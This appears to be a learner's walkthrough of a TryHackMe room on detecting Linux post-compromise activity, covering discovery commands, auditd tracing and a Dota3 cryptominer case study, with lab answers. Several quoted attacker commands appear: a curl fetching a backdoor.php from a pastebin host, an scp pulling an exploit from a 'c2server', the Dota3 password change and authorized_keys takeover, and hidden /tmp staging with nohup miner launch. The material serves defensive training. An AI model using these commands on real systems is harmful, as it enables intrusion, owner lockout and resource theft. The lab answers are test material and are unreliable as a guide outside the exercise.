# Linux Threat Detection 2

Explore the first actions of attackers after breaching a Linux server and learn how to detect them.

## Task 1: Introduction

### 1. Focus of the Room

* This room explores what happens after threat actors gain initial access to a Linux system: what commands they execute and what goals they pursue.
* You will examine common post-access attack techniques, learn how to spot them in logs, and investigate a real-world cryptominer infection from start to finish.

### 2. Learning Objectives & Prerequisites

* **Learning Objectives:**
* Explore how to identify Discovery commands in logs.
* Learn common threats endangering Linux servers.
* Know how attackers upload malware onto their victims.
* Practice your skills by uncovering a real cryptominer attack.


* **Prerequisites:**
* Complete the Linux Threat Detection 1 room.
* Review MITRE ATT&CK tactics and techniques.
* Know basic Linux commands such as `wget` or `grep`.



### 3. Lab Access & Environment Setup

* Start the Lab Machine using `Start Lab Machine` (opens in split view in ~2 minutes; use `Show Split View` if hidden).
* Some tasks require `root` privileges — switch using `sudo su`.
* **SSH / VM Credentials:**
* **Username:** `ubuntu`
* **Password:** `Secure!`
* **Connection:** SSH (`ssh ubuntu@MACHINE_IP`) or split-view terminal.





---

## Task 2: Discovery Overview

### 1. How Linux Breaches Unfold (Automated Botnets → Human Operators)

* Attackers often land in an unfamiliar Linux command-line shell and immediately need to figure out where they are and what system they compromised.
* Most Linux breaches follow a three-stage handoff:
1. **Initial stage:** Botnets automate Initial Access (scanning and exploiting vulnerable targets at scale).
2. **Handoff stage:** Once an entry point is established, control is passed to a human operator.
3. **Final stage:** The human attacker manually performs post-exploitation actions (discovery, privilege escalation, persistence, payload deployment, etc.).



### 2. First Actions & Discovery Command Categories

* Threat actors typically run the same foundational Discovery commands regardless of their entry vector or final objective.
* The only common exception where Discovery is skipped is when attackers already know the target environment or when they are running an automated smash-and-grab campaign to drop a cryptominer and leave regardless of who owns the host.

| Discovery Goal | Typical Commands |
| --- | --- |
| **OS and Filesystem Discovery** | `pwd`, `ls /`, `env`, `uname -a`, `lsb_release -a`, `hostname` |
| **User and Groups Discovery** | `id`, `whoami`, `w`, `last`, `cat /etc/sudoers`, `cat /etc/passwd` |
| **Process and Network Discovery** | `ps aux`, `top`, `ip a`, `ip r`, `arp -a`, `ss -tnlp`, `netstat -tnlp` |
| **Cloud or Sandbox Discovery** | `systemd-detect-virt`, `lsmod`, `uptime`, `pgrep "<edr-or-sandbox>"` |

### 3. High-Signal Detection Tip: `whoami`

* Attackers rely on standard administrative commands, making context crucial.
* `whoami` deserves special attention: legitimate web apps or background services almost never need to run `whoami`, whereas human attackers (or post-exploit scripts) almost always execute it immediately after breaching a service to check what user context they landed in.
* Creating a SOC detection rule for unexpected `whoami` executions (especially spawned by web servers, databases, or application runtimes) is a high-value way to catch early post-exploitation.

### 4. Lab Questions & How to Verify on Your VM

Run these two commands directly in the VM terminal once it boots:

1. **Run `systemd-detect-virt` to detect the system's cloud/virtualization environment:**
```bash
systemd-detect-virt

```


* **Answer:** `Amazon`


2. **Run `ps aux` and look for EDR or antivirus processes:**
```bash
ps aux

```


*(Or filter for common Linux AV/EDR binaries if the output is long: `ps aux | grep -E "clam|falcon|wazuh|ossec|defender|edr|sophos|sentinel"`)*
* **Verification:** Check the `COMMAND` column in `ps aux` for the running antimalware/EDR process and copy its exact full path.
* **Answer:** `/var/lib/ultrasec/malscan`

<img width="811" height="856" alt="full path of antimalware" src="https://github.com/user-attachments/assets/ca26c52e-f241-415f-ba43-c7394f21c68c" />

---

What each directory in the path means in Linux:

* `/var` (variable data): Stores files and state data that change while the system runs (logs, databases, spool files, application state).
* `/var/lib`: Holds persistent state information and internal files for installed applications/services.
* `/ultrasec`: A custom/simulated security vendor folder created for this TryHackMe lab (representing an EDR/antivirus product named UltraSec).
* `/malscan`: The actual malware-scanning script/program (malware scanner) running under `/bin/bash` as root (PID 630), using 56.8% CPU (`Rs` = running).

Why an attacker looks for this (and why it matters in SOC/DFIR):

* When an attacker runs `ps aux` during Discovery, they scan the `COMMAND` column to see if security agents (like CrowdStrike, Defender, Wazuh, ClamAV, or here `ultrasec/malscan`) are actively monitoring the host.
* Notice also how it's launched: `/bin/bash /var/lib/ultrasec/malscan` meaning bash is executing the `malscan` script directly.

### Extra SOC / DFIR & Interview Notes

* **MITRE ATT&CK Mapping for Task 2 (Discovery — `TA0007`):**
* `uname -a`, `lsb_release -a`, `hostname` → `T1082` (System Information Discovery)
* `id`, `whoami`, `cat /etc/passwd` → `T1033` (System Owner/User Discovery) & `T1087.001` (Local Account Discovery)
* `ps aux`, `top` → `T1057` (Process Discovery)
* `ip a`, `ip r`, `arp -a` → `T1016` (System Network Configuration Discovery)
* `ss -tnlp`, `netstat -tnlp` → `T1049` (System Network Connections Discovery)
* `systemd-detect-virt`, `lsmod` → `T1497.001` (Virtualization/Sandbox Evasion: System Checks)


* **Why `whoami` Spikes Matter in SIEM / Auditd:** An admin logging in via SSH and running `whoami` is normal; `www-data`, `nginx`, `apache`, `tomcat`, or `postgres` executing `/usr/bin/whoami` or `/usr/bin/id` is a classic post-exploitation triage signal following RCE or webshell access.
* **Why Attackers Run `systemd-detect-virt` & `pgrep`:** Before deploying noisy payloads, attackers check if they are inside a sandbox/analysis VM or cloud instance (for cloud metadata theft like IMDS) and check whether EDR/AV agents are running so they know whether to evade, tamper, or abort.

---

## Task 3: Detecting Discovery

### 1. Specialized Discovery (Beyond Initial Recon)

* After initial discovery, threat actors often run more targeted commands aligned with their specific objective:
* **Data stealers / credential hunters:** search for saved credentials, secrets, config files, and private keys.
* **Cryptominers:** inspect CPU/GPU capabilities, cores, and memory to gauge mining performance.
* **Botnets / lateral scanners:** probe internal hosts and open ports to find additional targets.


* Some malware combines multiple objectives (credential theft, cryptomining, and propagation) into a single campaign or script.

| Attack Objective | Typical Commands |
| --- | --- |
| **Find and steal credentials and other sensitive data** | `history` |
| **Identify how suitable the system is for crypto mining** | `cat /proc/cpuinfo`, `lscpu` |
| **Scan the internal network for other future victims** | `ping <ip>`, `for ip in 192.168.1.{1..254}; do nc -w 1 $ip 22 done` |

### 2. Detecting Discovery & Why Context Matters

* Detecting Discovery commands is straightforward when using `auditd` or other runtime monitoring tools:
1. Configure `auditd` to log relevant executions (`execve` / command rules).
2. Hunt for Discovery activity via a SIEM or `ausearch`.


* **The real challenge:** Determining whether a command came from an attacker, a legitimate service, or an IT administrator.
* **Context is critical:**
* A web server suddenly spawning `whoami` is a strong red flag.
* An IT administrator searching for secrets with `find` and `grep` can also be suspicious/risky depending on authorization and intent.
* Conversely, a network monitoring tool periodically pinging local IP addresses is often expected behavior.




* Building a process tree reveals who or what initiated the activity.

### 3. Example Walkthrough: Tracing `whoami` with `ausearch`

The task shows how to trace a command backward and forward using `ausearch -i` (interactive/interpreted mode):

1. **Find the target command (`whoami`):**
```bash
ausearch -i -x whoami

```


* Shows `proctitle=whoami`, `exe=/usr/bin/whoami`, `pid=3907`, and `ppid=3898`.


2. **Trace the parent process (`pid=3898`):**
```bash
ausearch -i --pid 3898

```


* Reveals `proctitle=/bin/bash /tmp/lp.sh`, `exe=/usr/bin/bash`, `pid=3898`, and `ppid=3840`.


3. **Inspect sibling/child processes spawned by that parent (`ppid=3898`):**
```bash
ausearch -i --ppid 3898

```


* Uncovers additional commands run by `/tmp/lp.sh` (such as `find /home -name *secret*`), confirming malicious script behavior.



### 4. Investigation Scenario & How to Answer the Questions on Your VM

In this task's scenario, a SIEM alert flags a spike in Discovery commands starting with the `itsupport` user running `hostname`.
Follow this exact investigation flow on the VM:

* **What is the path of the script that initiated the "hostname" command?**
1. **Locate the `hostname` execution in auditd:**
```bash
sudo ausearch -i -x hostname

```


*(Or check `ausearch -i -ua itsupport` / `ausearch -i -ui itsupport` if needed to see `itsupport`'s audit events.)*
2. Note the `ppid` (parent process ID) of `hostname`.
3. **Check the parent process (`--pid <PPID>`) to find the initiating script:**
```bash
sudo ausearch -i --pid <PPID>

```


* This gives the full script path matching — in this case: `sudo ausearch -i --pid 3771`




* **Answer:** `/home/itsupport/debug.sh`

<img width="1099" height="279" alt="full path script debug" src="https://github.com/user-attachments/assets/86ddd476-13db-4359-b1a1-2fff57af0ca7" />

---

* **What was the last Discovery command launched by the script?**
1. **List all processes spawned by that script (`--ppid <SCRIPT_PID>`) to see the last Discovery command:**
```bash
sudo ausearch -i --ppid <SCRIPT_PID>

```


* In this case I found with this command: `sudo ausearch -i --ppid 3771 | grep proctitle`




* **Answer:** `ps -eo pid,ppid,cmd,%mem,%cpu --sort=-%cpu`

<img width="1098" height="415" alt="las script command " src="https://github.com/user-attachments/assets/655a800c-0fa6-4976-a8a1-345af09ec5fe" />

---

* **Looking at the script content, what's the email of the script author?**
1. **Read the script file to find the author's email address:**
```bash
sudo cat <SCRIPT_PATH>

```


* Look inside the script comments/body for the email — in this case I found with this command: `sudo grep -i "@" /home/itsupport/debug.sh`




* **Answer:** `greg@tryhackme.thm`

<img width="1090" height="855" alt="email the authot of script " src="https://github.com/user-attachments/assets/a0bf411f-b5d7-401c-91af-fff6dd95329c" />

---

### Extra SOC / DFIR & Interview Notes

* **`auid` vs. `uid` in `auditd`:** `auid` (Audit User ID / `loginuid`) tracks the original authenticated user session, while `uid` shows the effective user ID at the time of the syscall — helpful when tracking scripts, `sudo`, or user context shifts.
* **Why `find` + `.env` / `id_rsa` / `*secret*` Is High Severity:** `.env` files often hold API keys, database credentials, and cloud tokens; `id_rsa` (and SSH keys in `~/.ssh/`) can enable lateral movement; `/proc/cpuinfo` or `lscpu` + `free` often precedes cryptominer deployment; network sweeps (`ping` / `nc` / port scans) signal internal reconnaissance.
* **How to Explain This in a SOC Oral Assessment / Interview:** *"When a Discovery alert fires — like an unexpected `hostname` or `whoami` — I don't judge the command in isolation. I pivot in auditd or SIEM using `pid` and `ppid` to build the process tree, identify the parent shell or script, inspect all child commands it spawned, and read the script if still present on disk to understand intent and scope."*

---

## Task 4: Motivation for Attacks

### 1. "Hack and Forget" vs. Targeted Attacks

* After the Discovery phase, threat actors reveal their true motivation by deploying specialized malware or performing actions characteristic of a specific attack class.
* Linux breaches can be informally divided into two categories: **"Hack and Forget" attacks** and **targeted attacks**. This task focuses on **"Hack and Forget" attacks**.
* **Characteristics of "Hack and Forget" attacks:** Run at massive scale and focus on quick, automated gains (for example, continuously scanning the internet for exposed SSH ports with weak passwords like `"tryguessme"` to compromise a few victims every month).
* After a brief discovery step, the attack typically leads to one—or all three—of the following scenarios:
* **Install Cryptominer:** Earn money by abusing the victim's CPU/GPU to mine cryptocurrency.
* **Enroll to Botnet:** Add the compromised host to a botnet (such as Mirai) to conduct DDoS attacks and similar tasks.
* **Use as Proxy:** Use the victim server to send phishing emails, host malware, or route the attacker's malicious traffic.





### 2. Ingress Tool Transfer (MITRE ATT&CK `T1105`)

* To bring malware (such as a cryptominer or exploit script) onto a compromised Linux host, threat actors perform **Ingress Tool Transfer**.
* In the vast majority of cases, they rely on three built-in, preinstalled utilities:

| Command | Usage Example |
| --- | --- |
| **Wget** (download a file from a website) | `wget [https://github.com/xmrig/](https://github.com/xmrig/)[...]/xmrig-x64.tar.gz -O /tmp/miner.tar.gz` |
| **Curl** (make a request to a webpage / save output) | `curl --output /var/www/html/backdoor.php "[https://pastebin.thm/yTg0Ah6a](https://pastebin.thm/yTg0Ah6a)"` |
| **SSH** (transfer a file via `scp` or `sftp`) | `scp kali@c2server:/home/kali/cve-2021-4034.sh /tmp/cve-2021-4034.sh` |

### 3. Push vs. Pull File Transfers (When `auditd` Sees `scp` vs. When Only SSH Logs Show It)

* `wget`, `curl`, and outbound `scp` appear as process creation events in `auditd` and sometimes in Bash history.
* However, if the victim machine is reachable over SSH, an attacker can push a file from their own machine using `scp` or `sftp`. In that scenario, `auditd` on the victim does not record an interactive `scp` command initiated by the user—instead, you detect a new SSH login (the same principle applies to file transfer services like FTP or SMB):
* **Option 1 — Attacker Connects to Victim (Push):**
* Command runs on `attack-vm`: `scp ./malware.sh ubuntu@thm-vm:/tmp`
* How to detect on victim: Look for SSH logins in `/var/log/auth.log` (and file creation events in `/tmp`).


* **Option 2 — Victim Connects to Attacker (Pull):**
* Command runs on `thm-vm`: `scp attacker@attack-vm:./malware.sh /tmp`
* How to detect on victim: Look for the `scp` command in `auditd` logs.





### 4. Additional Detection Sources for Ingress Tool Transfer

Beyond `auditd` process creation events and authentication logs, a SOC team can detect Ingress Tool Transfer using three additional telemetry sources:

* **Network Traffic:**
* A download from an IP address previously seen in cyber attacks (e.g., flagged on VirusTotal).
* A download from a suspicious or known malicious domain (such as `qfpkvwgq.thm`).
* A download from a public service commonly used to host attack tools, such as GitHub.


* **File Events:**
* A newly created file inside temporary directories like `/tmp` or `/var/tmp`.
* A newly created file with suspicious or randomized naming patterns like `exploit`, `shell.php`, or `kF1pBsY5`.


* **Antivirus / EDR Alerts:**
* An EDR or antivirus alert triggering on a newly written malicious file or newly spawned process.



### How to Find the Answers on Your VM (Task 4 Questions)

Run these commands on your lab VM to inspect all `wget`, `curl`, and `scp` executions in `auditd`:

```bash
sudo ausearch -i -x wget
sudo ausearch -i -x curl
sudo ausearch -i -x scp

```

1. **From which domain was the Elastic agent downloaded?**
* Look at the `proctitle=` or `EXECVE` arguments in the `wget` or `curl` audit record that downloads the Elastic agent package (`elastic-agent-...`). Copy the exact domain name (for example, `artifacts.elastic.co` or whichever domain appears in the URL).
* In this case I found with this command: `sudo ausearch -i -x wget`
* **Answer:** `artifacts.elastic.co`

<img width="1097" height="735" alt="elastic domain download script " src="https://github.com/user-attachments/assets/3864d1d7-6452-4df3-82fe-39a8e8be76cc" />

---

2. **What is the full path to the downloaded "helper.sh" script?**
* Check the output flag (`-O` / `--output` or destination path) and `cwd=` in the `wget`, `curl`, or `scp` audit event referencing `helper.sh` (for example, `/tmp/helper.sh` or `/var/tmp/helper.sh`).
* In this case I found with this command: `ausearch -i -x curl`
* **Answer:** *(from output: `/var/tmp/helper.sh`)*

<img width="1113" height="367" alt="full path of helper sh" src="https://github.com/user-attachments/assets/83d0a755-337a-4a7f-8476-267a1068b641" />

---

3. **Which of the downloaded files is more likely to be malicious: The one downloaded with curl or wget?**
* Compare the URLs, domains, destinations (such as `/tmp` vs. an official vendor domain like Elastic), and user context (`auid`/`uid`) between the `curl` event and the `wget` event:
* One downloads a legitimate vendor agent (Elastic agent), while the other pulls a suspicious script/binary (like `helper.sh` from an untrusted source into a temp folder). Answer either `curl` or `wget` based on which command fetched the suspicious file!
* *"I look at four things: the domain reputation (`artifacts.elastic.co` vs. a typosquatted domain `drobbox-online.thm`), the protocol (`https` vs. plain `http`), the destination folder (`/var/tmp` is a classic staging directory), and the file type and user context (`helper.sh` script vs. an official vendor agent)."*


* **Answer:** `curl`
* **Why it is malicious (4 red flags):**
* **Typosquatting / fake domain:** `drobbox-online.thm` (with a double 'b' — it mimics the legitimate Dropbox service, but is actually an unknown/suspicious domain).
* **Unencrypted HTTP:** Uses plain `http://` instead of `https://`.
* **Suspicious script:** Downloads an executable shell script (`helper.sh`).
* **Temporary folder for concealment/staging:** Saves it directly to `/var/tmp/helper.sh` (a classic location for malware on Linux).





### Extra SOC / DFIR & Interview Notes

* **MITRE ATT&CK Mapping for Task 4:**
* `T1105` = Ingress Tool Transfer: Transferring tools or files from an external system into a compromised environment (`wget`, `curl`, `scp`, `sftp`, `ftp`).
* `T1496` = Resource Hijacking: Deploying cryptominers (like XMRig) to abuse compute resources.
* `T1090` = Proxy / `T1583` = Acquire Infrastructure: Repurposing compromised Linux hosts as botnet nodes or traffic proxies.


* **Living-off-the-Land Binaries (GTFOBins / LOLBins on Linux):** Attackers rarely upload a custom downloader first because `wget`, `curl`, `scp`, `python3` (`urllib`/`requests`), and `perl` are already present on most Linux distributions. Monitoring outbound network connections initiated by `curl` or `wget` — especially when spawned by a web server user (`www-data`, `nginx`) or pointing to raw pastebin/GitHub/IP URLs and saving to `/tmp` or `/dev/shm` — is a high-fidelity SOC detection pattern.
* **Why `/tmp`, `/var/tmp`, and `/dev/shm` Are Classic Staging Folders:** These directories are world-writable on Linux (`rwxrwxrwt`), allowing even low-privileged compromised service accounts (`www-data`, `ubuntu`, `nobody`) to drop and execute scripts or binaries without needing root permissions.
* **Exam-Ready English Summary:** *"In 'Hack and Forget' Linux attacks — often aimed at cryptomining, botnet enrollment, or proxy abuse — threat actors perform Ingress Tool Transfer (`T1105`) using built-in utilities like `wget`, `curl`, or `scp`. Defenders detect pull transfers via auditd process logs and push transfers via `/var/log/auth.log` SSH logins, corroborated by suspicious domains, new files in `/tmp` or `/var/tmp`, and EDR/AV alerts."*

---

## Task 5: Dota3: First Actions

### 1. Overview of Dota3 Malware Analysis

* In the following tasks, you see how the previously learned attack tactics appear in real-world intrusions.
* The walkthrough references CounterCraft and SANS research reports on **Dota3**, a simple yet well-known malware campaign that has infected and continues to infect many Linux systems worldwide (some commands are slightly simplified in the room for readability).

### 2. Stage 1 Initial Access (Botnet Scanning & SSH Brute-Force)

* A botnet comprising more than 2,000 distinct IP addresses across 94 countries continuously scans the internet for Linux machines with an exposed SSH service.
* The botnet runs automated brute-force attacks, primarily targeting the `root` user and testing the top 1,000 weak passwords.
* Once a valid password is guessed, one of the botnet hosts logs into the victim system via SSH to carry out the next stages of the intrusion.

### 3. Stage 2 Automated Discovery (Hardware Profiling & System Recon)

* Immediately inside the SSH session, the threat actor automates Discovery by executing a rapid sequence of commands.
* Even from the first three lines, an analyst can infer a cryptominer infection, since almost no other malware class prioritizes querying detailed CPU and RAM capacity right away:
* **Check CPU and RAM information:**
* `cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'` extracts the CPU model name.
* `free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'` checks total, used, and free RAM in megabytes.
* `lscpu | grep Model` checks CPU model details.


* **Unclear / integrity-check purpose:** `ls -lh $(which ls)` inspects the file size/permissions/symlink of the `ls` binary (often used to check if core binaries are BusyBox wrappers, tampered with, or running in a restricted/embedded environment).
* **Generic Discovery:**
* `crontab -l` lists scheduled cron jobs for the current user (checking for existing persistence or competing miners).
* `w` checks who is currently logged in and what they are running.
* `uname -m` checks machine hardware architecture (e.g., `x86_64`, `aarch64`) so the attacker downloads the matching miner binary.





### 4. Stage 3 Persistence & Competitor Lockout ("King of the Hill" Behavior)

* Although Persistence is not the main topic of this room, Dota3's next commands are easy to follow and demonstrate two classic post-exploitation goals: locking out competing botnets and locking out the legitimate owner while guaranteeing persistent access:
* **Change the compromised user's password** (to stop rival botnets using the same weak-password list from hijacking the machine):
```bash
echo -e "ubuntu123\nN2a96PU0mBfS\nN2a96PU0mBfS"|passwd|bash >> up.txt

```


* **Replace existing SSH `authorized_keys**` (deleting the legitimate administrator's keys to lock them out and inserting the attacker's public SSH key bearing the distinctive `mdrfckr` comment, then tightening permissions):
```bash
cd ~
rm -rf .ssh
mkdir .ssh
# Note the "mdrfckr" comment, unique to this attack
echo "ssh-rsa [ssh-key] mdrfckr" >> .ssh/authorized_keys
chmod -R go= ~/.ssh

```





### 5. Detecting the Dota3 Attack

* Dota3 remains widespread simply because many administrators still leave weak SSH passwords exposed.
* In a production SOC with a SIEM, defenders typically see correlated alerts:
1. An SSH login from a known malicious/botnet IP.
2. A burst/spike of Discovery commands right after login.
3. A signature match on the unique attack comment string `mdrfckr`.


* Manual detection relies on two primary log sources:

| Log Source / Command | What to Look For |
| --- | --- |
| **Auth Logs:** `cat /var/log/auth.log | grep "Accepted"` | Successful SSH logins following brute-force attempts or from suspicious IPs. |
| **Auditd Process Logs:** `ausearch -i -x [command]` | Execution of Discovery commands (such as `uname`, `lscpu`) and tracing their parent/origin process tree. |

### How to Investigate `/home/ubuntu/scenario` on Your VM (Task 5 Questions)

The task provides archived scenario logs inside `/home/ubuntu/scenario` (and notes that custom audit logs can be queried using `ausearch -i -if /home/ubuntu/scenario/audit.log`).
Run these commands on your VM to inspect the scenario logs:

```bash
ls -la /home/ubuntu/scenario

```

1. **Which IP address managed to brute-force the exposed SSH?**
```bash
grep "Accepted" /home/ubuntu/scenario/auth.log

```


*(If the file has a slightly different name inside `/home/ubuntu/scenario`, run `grep -i "Accepted" /home/ubuntu/scenario/*`.)*
* **What to look for:** The line showing `Accepted password for ... from <IP_ADDRESS> port ... ssh2` after failed brute-force attempts—copy that `<IP_ADDRESS>`.
* **Answer:** `45.9.148.125`

<img width="1177" height="394" alt="ip managed brute force " src="https://github.com/user-attachments/assets/28191025-ee66-455d-aca1-d234328ecc9b" />

---

2. **Which command did the attacker use to list the last logged-in users?**
```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep proctitle

```


* **What to look for:** Look through the Discovery commands in the `proctitle=` output for the standard Linux command that displays last logged-in users (typically `last` or `lastlog` — check the exact command name that appears in the log!).
* **Answer:** `last`
* *I have typed first this command:* `ausearch -i -if /home/ubuntu/scenario/audit.log | grep proctitle` *and then I take the last command `kernupd` and then I use the command:* `ausearch -i -if /home/ubuntu/scenario/audit.log -x kernupd`

<img width="1157" height="855" alt="last command " src="https://github.com/user-attachments/assets/cf40034c-8cd2-47a9-be2e-60ff0807ba48" />

---

<img width="1140" height="851" alt="kernupd" src="https://github.com/user-attachments/assets/ceab5045-cd48-4de3-9b87-9a6e567f9bc6" />

---

* *Result for the command:* `ausearch -i -if /home/ubuntu/scenario/audit.log -x kernupd` — *I saw the ppid `5393` and after that I typed the command:* `ausearch -i -if /home/ubuntu/scenario/audit.log --ppid 5393 | grep 'proctitle='`

<img width="1187" height="498" alt="ppid kernupd" src="https://github.com/user-attachments/assets/b2b5a9e4-3010-457a-b564-281707c9d727" />


3. **Which three EDR processes did the attacker look for with "egrep"?** *(Answer Format: Separated by a comma, in alphabetical order — e.g., proc1, proc2, proc3 or proc1,proc2,proc3)*
```bash
ausearch -i -if /home/ubuntu/scenario/audit.log -x egrep

```


*(Or check the `proctitle` list from step 2 for `ps aux | egrep ...` or `egrep`.)*
* *I have found with this command:* `ausearch -i -if /home/ubuntu/scenario/audit.log | grep -C 2 "egrep"`
* **What to look for:** Look at the regex pattern passed to `egrep` (for example `egrep "falcon|sentinel|wazuh"` or similar three process names), take those three process names, sort them in alphabetical order (A → Z), and separate them with a comma.
**Answer:** `ds_agent,falcon,sentinel`
  
<img width="1190" height="905" alt="egrep" src="https://github.com/user-attachments/assets/e8c3b51f-d452-4560-9dd0-998175251a8f" />

---

### Extra SOC / DFIR & Interview Notes

* **MITRE ATT&CK Mapping for Dota3's Initial Chain:**
* `T1110.001` Brute Force: Password Guessing: Automated SSH brute-forcing against `root` / weak passwords.
* `T1078` Valid Accounts: Logging in over SSH once credentials are guessed.
* `T1082` System Information Discovery: `cat /proc/cpuinfo`, `lscpu`, `uname -m`, `free -m`.
* `T1033` System Owner/User Discovery: `w`, `last` / `lastlog`.
* `T1057` Process Discovery / `T1518.001` Security Software Discovery: `ps aux | egrep ...` checking for running EDR/AV agents.
* `T1053.003` Scheduled Task/Job: Cron: `crontab -l`.
* `T1098.004` Account Manipulation: SSH Authorized Keys: Wiping `~/.ssh` and injecting `ssh-rsa ... mdrfckr` into `authorized_keys`.


* **Why `ls -lh $(which ls)` Appears in Cryptominer Scripts:** On embedded IoT devices or minimal containers, `/bin/ls` is often a symlink to `busybox`, whereas on full Linux servers it is a standalone ELF binary. Checking `ls -lh $(which ls)` helps automated botnet scripts fingerprint whether they landed on a full server vs. an IoT router (like Mirai targets) or whether a rootkit replaced core utilities.
* **Why Malware Changes Passwords & Wipes `.ssh`:** In commoditized SSH brute-force campaigns, dozens of botnets scan the exact same IP ranges with overlapping password lists. Changing the account password and overwriting `~/.ssh/authorized_keys` prevents rival miners from taking over the host and delays administrator recovery.
* **Exam-Ready English Summary:** *"Dota3 breaches Linux hosts via large-scale SSH password brute-forcing, immediately runs automated hardware and environment discovery (`cpuinfo`, `free`, `lscpu`, `uname`, user/EDR checks) to confirm suitability for cryptomining, and locks out both rival botnets and legitimate admins by changing the user password and overwriting `~/.ssh/authorized_keys` with a key tagged `mdrfckr`."*

---

## Task 6: Dota3: Miner Setup

### 1. Cryptominer Setup & Malware Transfer via SCP

* Continuing the Dota3 intrusion chain, threat actors have established persistence on the compromised host and now decide whether to deploy a cryptominer and supporting tools.
* Because they already have SSH access (and previously updated the account password), they transfer their payload via `scp` using that password.
* **Transfer example:**
```bash
user@bot-1672$ scp dota3.tar.gz ubuntu@victim:/tmp
[OK] Transfered dota3.tar.gz file to the victim

```



### 2. Staging in Hidden Directories Under `/tmp`

* After transferring `dota3.tar.gz`, attackers unpack it inside a hidden folder under `/tmp`, a common staging location for temporary malware files.
* Notice how the directory names mimic legitimate system folders/utilities to blend in and discourage IT staff from digging deeper during triage:
```bash
# Prepare a hidden /tmp/.X26-unix folder for malware
cd /tmp
rm -rf .X2*
mkdir .X26-unix
cd .X26-unix
# Unarchive malware to /tmp/.X26-unix/.rsync/c folder
tar xf dota3.tar.gz
sleep 3s
cd /tmp/.X26-unix/.rsync/c

```



### 3. Executing the Scanner (`tsm`), Cryptominer (`initall`), and `nohup`

* Finally, the threat actors run two binaries extracted from the archive:
1. **`tsm`:** A customized network scanner that probes internal networks for additional systems with exposed SSH services (port 22).
2. **`initall`:** An XMRig cryptominer binary that puts heavy load on the victim's CPU to generate mining revenue for the attackers.


* Both binaries are launched using `nohup`, which detaches processes from hangup signals so they keep running in the background even after the attacker closes the SSH session (often paired with `>> /dev/null 2>&1&` to suppress output and background the job):
```bash
# Scan the internal network with the "tsm" malware
nohup /tmp/.X26-unix/.rsync/c/tsm -p 22 [...] /tmp/up.txt 192.168 >> /dev/null 2>1&
sleep 8m
nohup /tmp/.X26-unix/.rsync/c/tsm -p 22 [...] /tmp/up.txt 172.16 >> /dev/null 2>1&
sleep 20m
# Run the actual cryptominer named "initall"
cd ..; nohup /tmp/.X26-unix/.rsync/initall 2>1&
# That's it, Dota3 attack is now completed!
exit 0

```



### 4. Detecting the Dota3 Miner Setup

* The room highlights common SOC rules, EDR alerts, and log indicators across three areas:
* **Auditd logs:**
* Creation of untrusted, hidden files and directories inside `/tmp`.
* Creation of files matching known malware names, such as `dota3.tar.gz`.
* Execution of commands commonly seen in attacks, such as `nohup`.


* **Network traffic:** Port 22 (SSH) scanning across broad internal ranges such as `192.168.*` and `172.16.*`.
* **EDR solution:** Detection/blocking of the XMRig cryptominer binary by most EDR agents.



### How to Find the Answers on Your VM (`/home/ubuntu/scenario`)

In the previous screenshot from your VM, you already saw the end of `/home/ubuntu/scenario/audit.log` showing `chmod +x /tmp/.apt/kernupd/kernupd`, `nohup /tmp/.apt/kernupd/kernupd`, and `nc -zvw1 10.10.12.1 22 ... 10.10.12.10 22`. Run these commands on your VM to get the exact scenario answers from `/home/ubuntu/scenario`:

1. **Inspect all `proctitle=` entries from the scenario audit log (especially around the end of the session):**
```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep "proctitle="

```


*(Or view the last 50 proctitle lines with `ausearch -i -if /home/ubuntu/scenario/audit.log | grep "proctitle=" | tail -n 50`.)*
2. **Check any file transfer / archive / scp / tar / nohup / kernupd entries:**
```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep -iE "tar|scp|nohup|kernupd|nc "

```



How to map each question to what you find in the scenario logs:

* **What is the name of the malicious archive that was transferred via SCP?**
* **Answer:** `kernupd.tar.gz`

<img width="1152" height="492" alt="kernupd name task 6" src="https://github.com/user-attachments/assets/91d89e13-70fc-4053-9ad0-e6a6ce901762" />

---

* **What was the full command line of the cryptominer launch?**
* Look at the exact `proctitle=` or `EXECVE` (`a0`, `a1`, ...) for launching the cryptominer binary (`kernupd` in the VM scenario — such as `nohup /tmp/.apt/kernupd/kernupd` — check the exact `proctitle=` string in your log!).
* *With the same command from previous question scroll down and find the full path.*
* **Answer:** `nohup /tmp/.apt/kernupd/kernupd`

<img width="1148" height="808" alt="full comand for kern tar gz" src="https://github.com/user-attachments/assets/cd8f41c1-fddf-43cd-8e8a-570ddade326b" />

---

* **Which IP address range did the attacker scan for an exposed SSH?**
* Look at the `nc -zvw1 ... 22` lines seen in your VM screenshot (`10.10.12.1` through `10.10.12.10` on port 22).
* **Answer:** `10.10.12.1-10.10.12.10`

<img width="1146" height="767" alt="scan ip _edited" src="https://github.com/user-attachments/assets/60891fc3-c409-4ec8-bbb3-ac1df5dfb032" />

---

### Extra SOC / DFIR & Interview Notes

* **MITRE ATT&CK Mapping for Task 6:**
* `T1105` Ingress Tool Transfer: Transferring the archive (`scp` / file upload) to the host.
* `T1564.001` Hide Artifacts: Hidden Files and Directories: Using dot-prefixed directories under `/tmp` (such as `/tmp/.X26-unix` or `/tmp/.apt`) to blend in with system/X11/package paths.
* `T1046` Network Service Discovery: Scanning TCP port 22 across IP ranges (`tsm` or `nc -zvw1 ... 22`).
* `T1496` Resource Hijacking: Running XMRig / cryptominer binaries (`initall` or `kernupd`) for unauthorized compute mining.


* **Why `nohup` + Backgrounding (`&`) Matters in Triage:** Legitimate interactive commands rarely need `nohup` unless an admin is intentionally detaching a long job. When an unscheduled user or suspicious parent process runs `nohup <binary-in-/tmp> ... &`, it strongly indicates background persistence/execution designed to survive session logout.
* **How to Explain This in an Oral Assessment / Interview:** *"Once attackers establish access, they stage archives in world-writable directories like `/tmp` using deceptive hidden names, unpack and run scanners (`tsm` or `nc` sweeps on port 22) to find more targets, and launch miners (like XMRig) under `nohup` so they persist in the background — which we detect via auditd process/file events, port-scan network telemetry, and EDR detections."*

* ---

* ## Task 7: Conclusion

### 1. Room Recap

* Throughout **Linux Threat Detection 2**, you examined `"Hack and Forget"` attacks on Linux from the earliest Discovery commands all the way to the final Impact (such as cryptomining, botnet enrollment, or proxy abuse).
* You practiced hunting and reconstructing each stage of an attack using `auditd` process logs and authentication logs (`/var/log/auth.log`), culminating in a full investigation of a real-world Dota3-style cryptominer intrusion.

### 2. Key Takeaways

